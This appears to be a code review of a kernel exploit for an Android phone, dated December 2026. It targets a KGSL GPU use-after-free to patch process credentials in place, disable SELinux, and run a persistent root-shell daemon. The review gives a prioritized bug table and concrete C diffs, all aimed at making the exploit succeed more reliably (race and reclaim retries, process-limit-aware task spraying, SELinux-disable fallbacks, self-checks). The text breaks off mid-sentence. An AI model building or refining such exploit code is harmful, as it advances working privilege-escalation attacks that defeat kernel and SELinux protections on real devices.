# Review 12 — temporary root v3 (`vsmart_kgsl_root.c`)

Date: 2026-12-20. Scope: read-only review of
`C:\Users\Ignat\Downloads\Experiment\vsmart\root\exploit\vsmart_kgsl_root.c` (2074 lines / 76,833 bytes,
identical to `vsmart_kgsl_root_v3.c`, md5-of-snapshot used for `juniper_root_v3`), plus
`TEMP_ROOT_v3_NOTES.md`, `agent_app_review_digest.md`, `cred_refcount_analysis.md` §2.3/§2.4/§8,
`v3_run.log`, `v23_run.log`, `v3_diag_sentinel.log`. No source edits; no adb / phone access.

Build/warning evidence (executed on this host, source untouched):
`zig cc -target aarch64-linux-musl -static -O2 -g -Wall -Wextra -o <temp> vsmart_kgsl_root.c -lpthread`
(zig 0.14.1) -> **exit 0, zero diagnostics** (1,381,640-byte output). Environment gotcha: `zig env` reports
its `lib_dir` as a *relative* path, so the command only works when cwd is the workspace root or
`ZIG_LIB_DIR=<...>/zig-x86_64-windows-0.14.1/lib` is set; otherwise clang dies with `FileNotFound` at 1:1.
Worth fixing in the build script/notes, not in the C source.

---

## 0. TL;DR

The v3 design (in-place cred patch via PTE alias window, keyrings kept, daemon forked from the patched
task) is sound and the refcount analysis holds (the kernel's `copy_creds` fork path calls
`prepare_creds`, so the daemon gets a private cred copy; `key_get`/`key_put` on `session_keyring` balance).
No high-severity memory-safety or privilege-boundary bug was found. The realistic weaknesses for
"improve the temporary root" are:

1. **Reliability on a bad boot**: a failed reclaim (`Reclaim incomplete`) is terminal — the 20 attempts only
   retry the KGSL race, never the reclaim; the user must reboot. The spray is also capped by the per-uid
   `RLIMIT_NPROC` without any check or warning, which is the most plausible cause of a boot-dependent miss.
2. **Failure paths that leave the selected child (and its copy of the listener fd) alive** for up to 10 s,
   so an immediate re-run fails with `EADDRINUSE` instead of retrying, and a partially-patched cred can
   produce a uid-0 capless child.
3. **A latent timing race**: the selected child gives up waiting for stage 2 after 10 s, but the parent's
   `pte_window_open` worst case is 64 x 200 ms = 12.8 s + ~0.9 s of maps. If it times out, the parent
   patches a cred of a task that has already exited/freed it.
4. **Daemon protocol hygiene**: `recv_fds` leaks any fds installed by the kernel on malformed/truncated
   SCM_RIGHTS (bounded in practice because the worker `_exit`s right after); `peer` is logged uninitialised
   when `getsockopt` fails; client env `LD_*` is passed straight into the root shell; workers are not
   reaped while idle; SIGHUP/SIGPIPE ignore is inherited into every root shell; no total request deadline.
5. **Diagnostics**: exit 1 for every failure, silent failure on protocol-version mismatch, no end-to-end
   `--ping` self-check before `ROOT_OK`, no keyring/FBE self-check, misleading `task=0x0`/`init=0x0`
   messages, no runtime kernel-build guard.
6. One real (if benign) memory-safety bug: an 8-byte heap over-read in the vestigial UDP-storage scan
   (lines 1766/1780), plus ~300 lines of unreachable v1/v2 code that can simply be deleted.

Everything marked **[SAFE]** is a local change with no behavioural risk and can be applied blind.
Everything marked **[TEST]** changes exploit timing/state or the protocol and must be verified on the
phone (test matrix in §6).

---

## 1. Bugs found (severity ordered)

| # | Severity | Where (line) | Bug | Fix |
|---|---|---|---|---|
| 1 | **Medium** (reliability) | 1476-1480 vs 765-783, 785-795, 1927-1935 | Selected child waits only 10 s (1000 x 10 ms) for stage 2, but the parent wakes it (1853) *before* `pte_window_open()` and `patch_cred_via_pte_window()`. Worst case `pte_window_open` = 64 candidates x 200 ms = 12.8 s, plus 3 x 300 ms in `pte_window_map`, > 10 s. On timeout the child exits its `usleep` loop, sees uid 2000, sets `stage = 3` and exits; its cred (usage 2) is freed via `exit_creds`. The parent then still maps the cred's physical page and patches it. The `usage == 0` sanity check (871) catches the usual case, but if the slab slot is reallocated to another uid-2000 cred with a valid session keyring during the window, the checks pass and the *wrong* task's cred is patched (then the parent aborts because `root_result != 0`). | Raise the child wait to 60 s (6000 x 10 ms) and add a `shared->abort` flag the parent sets on every failure path so the child exits immediately instead of lingering. |
| 2 | **Medium** (reliability) | 1859-1862, 1943-1945, 1969-1971, 2064-2072, 1267-1293 | On any failure after `stop_spray(..., selected_pid); created = 0;` (1850-1851) and after the selected child was woken (1853), the selected child is never killed/reaped. It exits by itself only after its 10 s stage-2 wait, and if the cred was patched it forks the daemon child, which waits 10 s for stage 4. Both inherited `root_listener`. While any copy of the listener fd is alive the abstract socket stays bound: an immediate re-run's `prepare_root_socket()` sees `root_daemon_alive() == 0` (nobody accepts), `bind()` fails `EADDRINUSE`, and main exits with "prepare root resources failed: Address already in use" instead of retrying. Also a partial cred patch (uid already zeroed, readback failed) yields a transient uid-0 capless child that forks a doomed daemon child. | On `rc != 0`: set `abort`, `kill(selected_pid, SIGTERM)`, and if `shared->daemon_forked > 0 && shared->daemon_stage != 1` `kill(shared->daemon_forked, SIGTERM)`; `waitpid(selected_pid, ...)` with bounded deadline. Only then close the listener and return. |
| 3 | **Low-Medium** (reliability) | 508-524, 1845-1849, 1685-1692 | "Reclaim incomplete" is terminal. `main`'s 20-attempt loop only retries the KGSL race (`attempt()`); once the race is won, `run_exploit()` does exactly one spray+scan and returns 1. No retry of race+reclaim in the same boot, although nothing persistent is left behind (spray killed, GPU objects freed, listener closed). `spray_tasks` is also not aware of `RLIMIT_NPROC` (13681 for uid 2000 on this device per digest P0-4; other shell processes/sessions consume the same uid budget), and `created < 100` (1692) is the only check; a capped spray is the most plausible source of a boot-dependent miss. | Restructure `main` to retry `attempt()` + `run_exploit()` up to N rounds (`JUNIPER_RECLAIM_ROUNDS`, default 2-3) when `run_exploit` reports "reclaim incomplete"; rebind listener per round (see diff §3.1). Compute the spray target from `getrlimit(RLIMIT_NPROC)` minus a margin, log `requested/created/rlimit`, and warn when `created < 0.95 * requested`. [TEST] |
| 4 | **Low** (memory safety) | 1766, 1779-1780 | Heap over-read: loop condition `off + 0xa0 <= PAGE_SIZE` allows `off = 4096 - 0xa0 = 3936`; `memcpy(&prev, page + off + 0xa0, 8)` then reads `page[4096..4103]`, 8 bytes past the 4096-byte `malloc(PAGE_SIZE)` at 1713. (`prot` at +0x28 and `next` at +0x98 end at exactly 4096, in bounds.) Reached on every page because `storage_gpu_va` never becomes non-zero (the UDP-storage pattern never matches in any log). | Change bound to `off + 0xa8 <= PAGE_SIZE`, or delete the whole vestigial UDP-storage scan and its variables (1719-1730, 1765-1792, 1672-1673, and the two dead blocks that use them) — see §4. **[SAFE]** |
| 5 | **Low** (diagnostics) | 1535-1541 | `snprintf(shared->error, ..., "daemon fork failed errno=%d", errno)` at 1537 is immediately overwritten by the generic `"cred patch did not produce uid zero"` at 1541 because `root_result` was set to -1. | Guard the generic message with `shared->error[0] == '\0'`. **[SAFE]** |
| 6 | **Low** (protocol) | 1138-1171 | `recv_fds`: on `got != 1`, `MSG_CTRUNC`, zero-byte + cmsg (defensive; a 0-byte stream send usually drops the cmsg), or a cmsg that fails the type/length test, any fds the kernel already installed into the receiver's fd table (up to 4, or fewer for short SCM_RIGHTS) are never closed. Today's only damage is a transient fd leak in the per-connection worker that `_exit(0)`s immediately after `serve_connection`; it becomes a real leak the moment the code is reused without fork. The `cmsg_len < CMSG_LEN(16)` comparison is also looser than the kernel's exact `CMSG_LEN(fdmax*4)` (cosmetic under the fixed 4-fd control buffer). | Walk cmsgs with `CMSG_FIRSTHDR/CMSG_NXTHDR`, close every SCM_RIGHTS fd on every error path, require `cmsg_len == CMSG_LEN(16)` and `CMSG_NXTHDR(&msg, cmsg) == NULL`. **[SAFE]** |
| 7 | **Low** (protocol) | 1307-1315 | `struct ucred peer;` is uninitialised; when `getsockopt` fails, `jdiag("auth denied uid=%u", peer.uid)` logs stack garbage. | `struct ucred peer = {0};`. **[SAFE]** |
| 8 | **Low** (diagnostics/robustness) | 1955-1966, 956-965 | SELinux confirmation false-fails when `/sys/fs/selinux/enforce` is not readable by the caller (an `untrusted_app` launcher only has `getattr` on selinuxfs). `dmode` stays `'1'`, `selinux_done = 0`, fallback `disable_selinux_via_pagetables()` still cannot read the file -> `mode` stays `'1'` -> `disabled = 0` -> returns -1 -> whole exploit aborts although SELinux *is* permissive. Also: `read()` return values are ignored (956-960, 2022); after a pattern match `break` is unconditional (965) even when the read failed or did not show `'0'`; and `start + 64` (944) can cross the mapped page if `phys_text_hint` were not page-aligned. | Trust child readback when parent open fails; accept `newval == 0` readback when the file is unreadable; check `read() == 1`; only `break` when confirmed; guard `start + 64 > PAGE_SIZE`. **[SAFE]** for shell; **[TEST]** for app launch |
| 9 | **Low** (daemon) | 1455-1457 | Workers exit and become zombies; they are only reaped after the *next* `accept4()` returns. A daemon that serves one `su` and goes idle keeps a zombie indefinitely (and one extra per closed connection until someone connects again). | Replace blocking `accept4` with `poll(root_listener, 1000)` + `while (waitpid(-1, NULL, WNOHANG) > 0);` every second (do **not** use `SIGCHLD = SIG_IGN`: ignore disposition survives `execv` into the root shell and breaks `wait`). **[SAFE]** |
| 10 | **Low** (daemon/behaviour) | 1419-1420 -> 1390/1393 | `signal(SIGHUP, SIG_IGN)` and `signal(SIGPIPE, SIG_IGN)` are set in `run_root_daemon` before the worker fork and are never reset in the worker child, so `/system/bin/sh` and every command it runs inherit SIGHUP and SIGPIPE ignored (survives `execv`). SIGHUP immunity for the daemon is intentional; leaking it into `su -c` children is a side effect (commands survive a dropped adb shell; `yes | head`-style pipelines see EPIPE as an error instead of dying). | In the `serve_connection` child, just before `execv`: `signal(SIGPIPE, SIG_DFL); signal(SIGHUP, SIG_DFL);` (the worker parent keeps them ignored for its own response write). **[TEST]** |
| 11 | **Low** (security hygiene) | 1381-1383 | `environ = envp; set_root_env(); execv(...)` runs with `uid == euid == 0`, so bionic does not enable AT_SECURE and the dynamic linker honours client-supplied `LD_PRELOAD`, `LD_LIBRARY_PATH`, `LD_DEBUG`, `MALLOC_*`. With the current shell-only boundary this is not an escalation (uid 2000 is already allowed to get root through this daemon), but it is an unnecessary vector into a root process and becomes relevant if the launcher-uid (app) acceptance from the digest is ever added. | In the worker child before exec: `unsetenv("LD_PRELOAD"); unsetenv("LD_LIBRARY_PATH"); unsetenv("LD_DEBUG"); unsetenv("LD_ASSUME_KERNEL"); unsetenv("MALLOC_CHECK_"); unsetenv("MALLOC_PERTURB_");`. **[SAFE]** |
| 12 | **Low** (security hygiene) | 1077, 1246 | `jdiag()` and `write_creds()` open `JUNIPER_DIAG_PATH` / `JUNIPER_CREDS_SENTINEL` in `/data/local/tmp` (writable by uid 2000) with `O_CREAT` and follow symlinks; a pre-planted symlink makes the root daemon append/truncate the target. Same domain is shell SID, so no SELinux gain, but `O_NOFOLLOW` is free. | Add `O_NOFOLLOW` to both opens. **[SAFE]** |
| 13 | **Low** (protocol UX) | 1257-1276, 1326-1333, 1650-1654 | `root_daemon_alive()` accepts a bare `'A'` from anyone on `@juniper_rootd` (any uid-2000 process can squat the name before the exploit and make it print `ROOT_DAEMON_ALREADY_RUNNING` + exit 0), and it is version-blind: an old daemon answers `'A'`, so a new binary reports "already running" and every `su` then dies with `recv_fds failed errno=71` (server side only) and an empty client error. On a bad header the server closes without any response (1326-1333) and the client silently returns 1. | Make liveness a real `su --ping` (see §3.3): server returns `status = JUNIPER_VERSION` and `uid/euid`; on bad header/version server writes `{JUNIPER_RESP_MAGIC, -EPROTO, 0, 0}` before closing; client prints "protocol mismatch / rebuild juniper_root" when `status < 0`. **[TEST]** (both sides) |
| 14 | **Low** (client UX) | 1552-1560, 1607-1612 | `client_connect()` retries 100 x 100 ms = **10 s** even when there is no socket at all (`ECONNREFUSED`), so `su` after a reboot or after the daemon is killed hangs 10 s before "unavailable". A client started while the exploit is still scanning connects successfully (listener is bound before the exploit at 495) and then blocks in `read_full(conn, &auth, 1)` (1608) with no timeout until the daemon starts or the listener closes; if the exploit fails, the client reports only "no handshake". | Connect retry: 20 x 50 ms (1 s) and return immediately on `EACCES/EPERM`; wrap the auth read and response read in `poll()` with a timeout (e.g. 30 s) and a clear message ("daemon not ready / exploit still running"). **[SAFE]** |
| 15 | **Low** (client) | 1627, 1115-1136 | If the caller closed fd 0/1/2 (e.g. `juniper_root su -c id 2>&-`), `sendmsg` fails `EBADF` and the client exits 1 with no message. | Before building `fds[]`, `fcntl(s, F_GETFD)` on 0/1/2; for each `EBADF`, `open("/dev/null", s == 0 ? O_RDONLY : O_WRONLY)` + `dup2`. **[SAFE]** |
| 16 | **Low** (robustness) | 426-427 | `while (!state.started) sched_yield();` is an unbounded busy-wait if the racer thread never runs. | Add a spin/deadline (e.g. 5 s) and `goto out` with "racer thread did not start". **[SAFE]** |
| 17 | **Low** (robustness) | 478-485 | `attempts`/`delay_us` from argv/env are unvalidated: `juniper_root -1` -> `strtoul` = 4294967295 -> ~136 years of 1 s retries; `delay_us` huge -> sleep in racer window. | Bounds-check (`attempts` 1..1000, `delay_us` <= 10 s) and reject garbage with exit 2. **[SAFE]** |
| 18 | **Trivial** (cleanup) | 1694-1697 | `gpu_setup()` partial failure does `goto out`, skipping `gpu_cleanup()`; draw-context/objects leak (until process exit closes the KGSL fd; no persistent kernel state). | Declare `struct gpu_state gpu = {0}; gpu.fd = -1;` change to `goto out_gpu`, guard `if (gpu->fd >= 0)` in `gpu_cleanup`. **[SAFE]** |
| 19 | **Trivial** (cleanup) | 708-717 | `create_mmap_spray()` sets `mmap_spray_done = i + 1` only after all 5 pages of slot `i`; if `mmap()` fails at `j > 0`, the `j` pages already mapped in that slot are never `munmap`ped. | Set `mmap_spray_done = i + 1` before the inner loop (`munmap` of an unmapped address is a harmless no-op). **[SAFE]** |
| 20 | **Trivial** (cosmetic) | 1947-1950, 260, 2054 | `shared->init_task` is never written, so `ROOT_STAGE ... init=0x0` always prints 0; `ROOT_OK ... client=/data/local/tmp/juniper_root` hardcodes a path; `shared->daemon_errno` is never set (always 0 in `DAEMON_STAGE`); `shared->observed_uid`, `child_step`, `task_list`, most `sid_*`/`command_*` fields are write-only or never touched. | Remove from the print or set; delete unused fields (see §4). **[SAFE]** |
| 21 | **Trivial** (robustness) | 1797-1805 | `TASK_FOUND` validation: `comm` "CORAL%05d" + `atoi` + `find_slot(pid)` + `kill(pid,0)` is a decent heuristic; `found_va` is the GPU VA of the task page, yet the failure message at 1846 prints it as `task=0x%llx` (`task=0x0` when not found), conflating "no task" with "no PT candidate". | Print `task_found=%d task_page=0x%llx pt_candidates=%u` and also log `tasks_created`, which failure mode occurred. **[SAFE]** |

Not a bug, but a residual assumption worth knowing: `pte_window_map()` writes a PTE through a GPU DMA
write and relies on `usleep(300ms)` for CPU visibility (no cache maintenance). Every use is followed by a
content sanity check (calibration values, cred fields, SELinux byte), so a stale cache line shows up as a
failed candidate/verification rather than corruption; it has worked in every logged run. The `~300 ms`
sleeps are part of the 12.8 s + 0.9 s worst case in Bug #1.

---

## 2. Prioritized improvements

### P0 — reliability (do first)

1. **Bound the child/parent handshake (Bug #1, #2).** `selected_child` wait 60 s + `abort` flag; on any
   parent failure kill the selected child (and an unreleased daemon child) and waitpid before closing the
   listener. [TEST]
2. **Retry race + reclaim in-process (Bug #3, §3.1).** Return a distinct "reclaim incomplete" code from
   `run_exploit`, rebind the listener, re-run `attempt()` on the same boot up to a few rounds. [TEST]
3. **Spray headroom from `RLIMIT_NPROC` + diagnostics (Bug #3, §3.2).** Log `requested/created/rlimit`;
   warn when capped; cap target at `rlimit - margin`. [TEST]
4. **Delete the vestigial UDP-storage scan / fix the OOB bound (Bug #4, §4).** [SAFE]
5. **SELinux verification fallback (Bug #8, §3.5).** [SAFE] for shell, [TEST] for app.
6. **Small safe bug fixes:** #5, #6, #7, #12, #14, #15, #16, #17, #18, #19, #21. [SAFE]

### P1 — daemon protocol security / robustness

7. **`recv_fds` hardening (Bug #6, §3.4):** close all installed fds on every error path; exact cmsg
   length; reject extra cmsgs; clear `errno` on the clean EOF path (a stray `EINTR` currently can log a
   spurious `recv_fds failed errno=4`). [SAFE]
8. **Liveness/version handshake (Bug #13, §3.3):** `--ping` returning `{magic, JUNIPER_VERSION, uid, euid}`;
   error response on bad header; client decodes negative status; `root_daemon_alive()` uses ping instead of
   a bare `'A'`. [TEST]
9. **Worker hygiene (Bugs #9, #10, #11):** poll+reap loop; reset `SIGPIPE`/`SIGHUP` in the exec child;
   `unsetenv` the `LD_*`/`MALLOC_*` set. [SAFE]/[TEST]
10. **Request deadlines:** replace per-read `SO_RCVTIMEO=5s` (1444-1445) with a total 5 s deadline enforced
    via `poll()` across `recv_fds` + header + vectors, and set `SO_SNDTIMEO` so a client that stops reading
    cannot pin a root worker forever. Cap concurrent workers (e.g. 64) — a uid-2000 client can currently
    open connections in a loop (same privilege, but cheap to bound). [SAFE]
11. **Consistent peer check / future app launch:** keep `uid 0 || 2000` for the temporary root; if the
    launcher-uid acceptance from the digest is ever added, remember `root_daemon_alive()` must also use a
    path that works for a non-2000 uid (otherwise `'D'` -> "not alive" -> `bind` `EADDRINUSE`, digest P0-1).
    Zero-init `peer` (Bug #7) and optionally `jdiag("conn uid=%u pid=%d\n")` on accept. [SAFE]

### P2 — diagnostics, SELinux, keyring

12. **End-to-end self-check before `ROOT_OK` (§3.6):** after `daemon_stage == 1`, the parent forks a child
    that runs the real client path `su --ping`; require exit 0 (and response `uid==0 && euid==0`). Only
    then print `ROOT_OK`. [TEST]
13. **Keyring / FBE self-check (§3.7):** in `selected_child` after `getuid() == 0`, create+write+unlink
    `/data/local/tmp/.juniper_keycheck` and record `keyring_errno` in `shared_state`; fail early with a
    clear message if `ENOKEY` (126). This directly validates that `session_keyring` survived the patch
    (the whole reason for in-place patching). [TEST]
14. **Record the initial SELinux state (§3.5):** read `/sys/fs/selinux/enforce` before writing, store in
    `shared_state`, print `SELINUX_INITIAL=...`; note that restoring enforcing is a one-liner through the
    root shell (`su -c 'setenforce 1'`) and is **not** done automatically — the daemon inherits the
    `shell` SID and stays permissive until reboot. Document this in `TEMP_ROOT_v3_NOTES.md`.
15. **Structured exit codes:** currently every exploit failure returns 1 (`RACE_NOT_WON` 1, reclaim 1,
    cred patch 1, SELinux 1, daemon 1). Suggest: 0 ok / already running; 2 bad usage; 3 race not won;
    4 reclaim incomplete; 5 PTE window; 6 cred patch; 7 SELinux; 8 daemon start; 9 self-check failed.
    Makes app/script automation and log triage trivial.
16. **`jdiag` checkpoints for the exploit phase:** the exploit currently prints only to stdout/stderr, which
    is lost if the adb shell drops. Add `jdiag("stage=race_won ...")`, `task_found`, `pt_candidate`,
    `pte_alias`, `cred_patched`, `selinux_done`, `daemon_ready`, `root_ok`, and every failure with
    `boot_id` and `uptime` (read `/proc/uptime` once). [SAFE]
17. **`--status` / `--version` client modes:** `--version` prints `JUNIPER_VERSION` and, if the daemon is
    alive, its ping result; `--status` prints current `boot_id`, sentinel `boot_id`/`phase`/`pid`, ping
    result, `getenforce`. Low effort, high day-to-day value.
18. **Kernel guard (§4):** before any exploit I/O, check `/proc/version` contains `4.14.117-perf` and refuse
    with exit 2 otherwise — the hardcoded task/cred offsets would corrupt an unknown kernel. [SAFE]

### P3 — code quality / portability

19. **Dead-code removal (§4):** ~300 lines (socket holder + `storage_round`, both fake-cred blocks,
    unused fields/constants, `root_log_fd`). [SAFE]
20. **Diagnostics polish:** `gpu_setup` failure prints `"Success"` because errno is stale — set `errno =
    ENODEV` or print the failing step; print `strerror` where missing; `task=0x0`/`init=0x0` fixes (#20, #21).
21. **Atomic access helpers** for `shared->stage/root_result/daemon_stage` (plain `volatile` loads at 1531,
    1540, 2039 etc. rely on compiler reloading; works on aarch64 but a `load_acquire/store_release` helper
    makes the intent enforceable).
22. **Single target profile struct** for all kernel constants (offsets, symbol addresses, `UAF_*` ranges)
    plus the uname/BUILD_ID check; that is the only real portability work and it is explicitly not a
    priority. There is no KASLR relocation of the *symbols* (slide is computed from `sched_class` and
    validated 2 MB aligned, `slide >= 0`) and the physical image base `0x40080000 + slide` is validated by
    the `kimage_voffset`/`memstart_addr` readback checks (842-846).
23. **Build notes:** document `ZIG_LIB_DIR` / cwd requirement for `zig cc` (§ header).

---

## 3. Concrete diffs

### 3.1 Reclaim retry in `main()` + distinct failure code (Bugs #1/#2/#3)

`run_exploit` currently returns `rc` (0/1). Add an out-param or return 2 for "reclaim incomplete"
(set `*reclaim_incomplete = 1` at 1845-1849), and restructure `main` 508-524:

```c
unsigned int rounds = 3;
if ((env = getenv("JUNIPER_RECLAIM_ROUNDS")) != NULL && *env)
    rounds = (unsigned int)strtoul(env, NULL, 0);
int rc = 1;
for (unsigned int round = 1; round <= rounds && rc != 0; ++round) {
    int won = 0;
    for (unsigned int i = 1; i <= attempts; ++i) {
        printf("attempt=%u round=%u\n", i, round);
        if (attempt(delay_us, &won, &fd, &res) == 0 && won) {
            printf("RACE_WON attempt=%u round=%u delay_us=%u\n", i, round, delay_us);
            break;
        }
        usleep(1000000);
    }
    if (!won) { printf("RACE_NOT_WON\n"); rc = 1; break; }
    free_object(fd, &res.uaf_id);
    int reclaim_incomplete = 0;
    rc = run_exploit(fd, &res, delay_us, shared, &reclaim_incomplete);
    cleanup(fd, &res);
    close(fd);
    fd = -1;
    memset(&res, 0, sizeof(res));
    if (rc == 0) { printf("ROOT_DAEMON_DETACHED\n"); break; }
    if (!reclaim_incomplete) break;
    printf("RECLAIM_RETRY next_round=%u\n", round + 1);
    root_listener = prepare_root_socket();   /* run_exploit closed the old one */
    if (root_listener < 0) { rc = 1; break; }
}
munmap(shared, sizeof(*shared));
return rc;
```

Notes:
* `run_exploit`'s `out:` must have already killed/reaped the selected + unreleased daemon child
  (Bug #2 diff below), otherwise `prepare_root_socket()` hits `EADDRINUSE` on the forged listener.
* `root_listener` was opened before `shared` is re-used; `run_exploit` closes it at 2067-2068, so the
  rebind is required each round. `root_null_fd` is closed by `run_exploit` too at 2071-2072 — reopen it
  in the loop (`root_null_fd = open("/dev/null", O_RDWR | O_CLOEXEC);`) or stop closing it in `out:`.
* After a failed round the old UAF object is already freed (`uaf_id == 0`) and its pages are owned by
  kernel objects again; do **not** free it twice. A fresh `attempt()` allocates fresh objects and re-wins
  the race. Whether KGSL tolerates a second race in one boot is the main [TEST] question (watch dmesg
  WARN/oops counts and `/sys/kernel/debug/kgsl` if mounted).

### 3.2 NPROC-aware spray (Bug #3)

Before `spray_tasks` (1689-1691):

```c
unsigned int spray_target = SPRAY_INITIAL;
struct rlimit nproc;
if (getrlimit(RLIMIT_NPROC, &nproc) == 0 && nproc.rlim_cur != RLIM_INFINITY) {
    unsigned int room = nproc.rlim_cur > 256 ? (unsigned int)nproc.rlim_cur - 256 : 0;
    if (room < spray_target) spray_target = room;
}
printf("SPRAY_TARGET requested=%u effective=%u rlimit=%llu\n", SPRAY_INITIAL, spray_target,
       (unsigned long long)(nproc.rlim_cur == RLIM_INFINITY ? 0 : nproc.rlim_cur));
created = (unsigned int)spray_tasks(shared, spray_target);
printf("tasks_created=%u/%u\n", created, spray_target);
if (created < 100) goto out;
if (created + 100 < spray_target)
    fprintf(stderr, "warning: spray capped (%u/%u) - RLIMIT_NPROC is shared per uid\n", created, spray_target);
```

### 3.3 Ping/version liveness and bad-header response (Bug #13)

Server (`serve_connection`):

```c
/* 1326-1333 */
if (!read_full(conn, &header, sizeof(header)) || header.magic != JUNIPER_REQ_MAGIC ||
    header.version != JUNIPER_VERSION || header.argc == 0 || header.argc > JUNIPER_MAX_ARGC ||
    header.envc > JUNIPER_MAX_ENVC) {
    struct jresp_header rej = {JUNIPER_RESP_MAGIC, -(int32_t)EPROTO, 0, 0};
    (void)write_full(conn, &rej, sizeof(rej));
    close_fd_set(fds, JUNIPER_PASSED_FDS);
    jdiag("bad request header magic=0x%x ver=%u\n", header.magic, header.version);
    return;
}
/* 1345-1347: ping echoes the server's protocol version in status */
struct jresp_header response = {JUNIPER_RESP_MAGIC, (int32_t)JUNIPER_VERSION,
                                (uint32_t)getuid(), (uint32_t)geteuid()};
```

Client (`run_client`):

```c
/* 1650-1656 */
if (!read_full(conn, &response, sizeof(response)) || response.magic != JUNIPER_RESP_MAGIC) {
    fprintf(stderr, "vsmart root daemon: no/invalid response (daemon dead or protocol mismatch)\n");
    close(conn);
    return 1;
}
close(conn);
if (response.status == -(int32_t)EPROTO) {
    fprintf(stderr, "vsmart root daemon: protocol mismatch - replace /data/local/tmp/juniper_root\n");
    return 1;
}
if (argc >= 2 && strcmp(argv[1], "--ping") == 0) {
    if (response.status != (int32_t)JUNIPER_VERSION) {
        fprintf(stderr, "vsmart root daemon: version mismatch daemon=%d client=%u\n",
                response.status, JUNIPER_VERSION);
        return 1;
    }
    return (response.uid == 0 && response.euid == 0) ? 0 : 1;
}
return response.status;
```

`root_daemon_alive()` (1257-1276) then becomes: connect, build `fds = /dev/null,/dev/null,/dev/null,cwd`,
send fds + header (`argc = 2`, argv `{"su","--ping"}`, `envc = 0`), `shutdown(SHUT_WR)`, read 16-byte
response, require magic + `status == JUNIPER_VERSION` + `uid == 0` + `euid == 0`. (Keep the old `'A'`
handshake for the connection; ping is sent on the same connection.)

### 3.4 `recv_fds` error-path fd close (Bug #6)

```c
static void close_cmsg_fds(struct msghdr *msg)
{
    for (struct cmsghdr *c = CMSG_FIRSTHDR(msg); c != NULL; c = CMSG_NXTHDR(msg, c)) {
        if (c->cmsg_level == SOL_SOCKET && c->cmsg_type == SCM_RIGHTS) {
            size_t n = (c->cmsg_len - CMSG_LEN(0)) / sizeof(int);
            int *f = (int *)CMSG_DATA(c);
            for (size_t i = 0; i < n; ++i)
                if (f[i] >= 0) close(f[i]);
        }
    }
}
```

In `recv_fds`:
* `if (got == 0) { close_cmsg_fds(&msg); errno = 0; return 0; }` (0-byte + cmsg sends are possible).
* `if (got != 1 || (msg.msg_flags & MSG_CTRUNC)) { close_cmsg_fds(&msg); errno = EPROTO; return 0; }`
* cmsg validation: `cmsg == NULL || cmsg->cmsg_level != SOL_SOCKET || cmsg->cmsg_type != SCM_RIGHTS ||
  cmsg->cmsg_len != CMSG_LEN(sizeof(int) * JUNIPER_PASSED_FDS) || CMSG_NXTHDR(&msg, cmsg) != NULL`
  -> `close_cmsg_fds(&msg); errno = EPROTO; return 0;`

### 3.5 SELinux fallbacks (Bug #8)

```c
/* run_exploit 1955-1966 */
int selinux_done = 0;
if (shared->selinux_direct == 1) {
    char dmode = '1';
    int dfd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
    if (dfd >= 0) {
        ssize_t rr = read(dfd, &dmode, 1);
        close(dfd);
        selinux_done = (rr == 1 && dmode == '0');
    } else {
        selinux_done = 1;   /* the uid-0 child already wrote 0 and read back 0 */
    }
}
```

```c
/* disable_selinux_via_pagetables 938-965 */
size_t start = (size_t)(physical & 0xfffULL);
if (start + 64 > PAGE_SIZE)
    continue;
...
*(volatile uint8_t *)(target + start) = 0;   /* 1-byte store; was a 32-bit store */
__sync_synchronize();
usleep(100000);
uint32_t newval = *(volatile uint32_t *)(target + start);
char mode = '1';
int read_ok = 0;
int enforce = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
if (enforce >= 0) {
    read_ok = read(enforce, &mode, 1) == 1;
    close(enforce);
}
printf("SELINUX_ENFORCING_WRITE base=0x%llx new=%u mode=%c\n", ...);
if (mode == '0' || (!read_ok && newval == 0)) {
    disabled = 1;
    break;
}
/* else: matched pattern was not the real variable - keep trying other bases */
```

Also record the initial value in `selected_child` (`shared->selinux_initial` field) before writing.

### 3.6 End-to-end ping self-check before `ROOT_OK` (P2-12)

In `run_exploit` after `if (shared->daemon_stage != 1) goto out_gpu;` (2052-2053):

```c
pid_t chk = fork();
if (chk == 0) {
    char *pav[] = {"su", "--ping", NULL};
    _exit(run_client(2, pav));
}
int cst = 0;
if (chk > 0) { while (waitpid(chk, &cst, 0) < 0 && errno == EINTR) ; }
if (chk < 0 || !WIFEXITED(cst) || WEXITSTATUS(cst) != 0) {
    fprintf(stderr, "daemon self-check (su --ping) failed\n");
    goto out_gpu;
}
printf("SELFCHECK_PING_OK\n");
```

(This requires the `--ping` handling from §3.3, and `run_client` must not inherit the parent's ignored
SIGHUP in a way that matters — it doesn't.)

### 3.7 Keyring / FBE self-check (P2-13)

In `shared_state` add `volatile int keyring_errno;`. In `selected_child`, inside `if (shared->root_result == 0)`
before the `/sys/fs/selinux/enforce` block:

```c
int kfd = open("/data/local/tmp/.juniper_keycheck",
               O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC | O_NOFOLLOW, 0600);
shared->keyring_errno = kfd < 0 ? errno : 0;
if (kfd >= 0) {
    ssize_t wr = write(kfd, "ok", 2);
    close(kfd);
    unlink("/data/local/tmp/.juniper_keycheck");
    if (wr != 2) shared->keyring_errno = EIO;
}
```

Parent: after `shared->root_result == 0`, require `shared->keyring_errno == 0`, else print
`KEYRING_CHECK failed errno=%d (session_keyring lost -> FBE ENOKEY)` and abort.

### 3.8 Error-message overwrite (Bug #5)

```c
/* 1540-1541 */
if (shared->root_result != 0 && shared->error[0] == '\0')
    snprintf(shared->error, sizeof(shared->error), "cred patch did not produce uid zero");
```

### 3.9 Kill selected/daemon child on failure (Bug #2)

At the top of `run_exploit`'s `out:` label (2064), before `stop_spray`/closing listener:

```c
if (rc != 0) {
    if (selected_pid > 0) {
        __atomic_store_n(&shared->abort, 1, __ATOMIC_RELEASE);  /* new field; checked by child loops */
        if (created == 0)
            kill(selected_pid, SIGTERM);
        for (int i = 0; i < 100; ++i) {
            if (waitpid(selected_pid, NULL, WNOHANG) == selected_pid) { selected_pid = 0; break; }
            usleep(10000);
        }
        if (selected_pid > 0) { kill(selected_pid, SIGKILL); waitpid(selected_pid, NULL, 0); }
        selected_pid = 0;
    }
    pid_t dp = (pid_t)shared->daemon_forked;
    if (dp > 0 && shared->daemon_stage != 1)
        kill(dp, SIGTERM);
}
```

Note: the daemon child is a child of the selected child, not of the parent; kill+selected-exit is enough
(init reaps it). If `created != 0` the `stop_spray` below also kills all spray children including the
